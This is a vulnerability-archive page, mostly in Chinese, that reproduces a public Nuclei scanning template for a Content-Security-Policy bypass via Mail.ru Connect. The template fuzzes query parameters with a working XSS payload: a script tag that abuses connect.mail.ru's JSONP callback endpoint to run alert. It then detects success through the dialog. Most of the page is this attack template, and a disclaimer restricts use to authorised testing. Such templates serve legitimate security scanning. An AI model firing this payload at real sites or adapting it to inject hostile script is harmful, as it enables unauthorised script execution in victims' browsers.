---
title: 'mailru-connect-csp-bypass: Content-Security-Policy Bypass - Mail.ru Connect'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Mail.ru Connect
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/mailru-connect-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/jM8Tgj1EeA9vsGBq3CKSB8sekQpqNc2Ka9rnua8eNG7FpRrEbcLYlNZueyix2rXOpBu2nrpMf2ifufZ6XVA_1igeYGDAq6gM5yZPVSXQXrQp3wEUQNFuXMQnVw
references:
- https://s4e.io/tools/mailru-connect-content-security-policy-bypass-scanner
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.cobalt.io/blog/csp-and-bypasses
- https://payatu.com/blog/content-security-policy/
---

# mailru-connect-csp-bypass: Content-Security-Policy Bypass - Mail.ru Connect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jM8Tgj1EeA9vsGBq3CKSB8sekQpqNc2Ka9rnua8eNG7FpRrEbcLYlNZueyix2rXOpBu2nrpMf2ifufZ6XVA_1igeYGDAq6gM5yZPVSXQXrQp3wEUQNFuXMQnVw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Mail.ru Connect
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: mailru-connect-csp-bypass

info:
  name: Content-Security-Policy Bypass - Mail.ru Connect
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,mailru-connect,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "mail.ru"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: mailru_connect_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://connect.mail.ru/share_count?url_list=x&callback=1&func=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "mailru_connect_csp_xss == true"
# digest: 490a004630440220047b23ebefd331bb053177c3694a01b768521c53a1de2fe3841f70cc5094525902204450faa3de16abe8ea8f720d8b5395dc5f291ea1452e980c686433458e7f7cfd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mailru-connect-csp-bypass-content-security-policy-bypass-mail-ru-connect.yaml`](../../pocs/2025/2025_mailru-connect-csp-bypass-content-security-policy-bypass-mail-ru-connect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/mailru-connect-csp-bypass.yaml
- https://s4e.io/tools/mailru-connect-content-security-policy-bypass-scanner
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.cobalt.io/blog/csp-and-bypasses
- https://payatu.com/blog/content-security-policy/
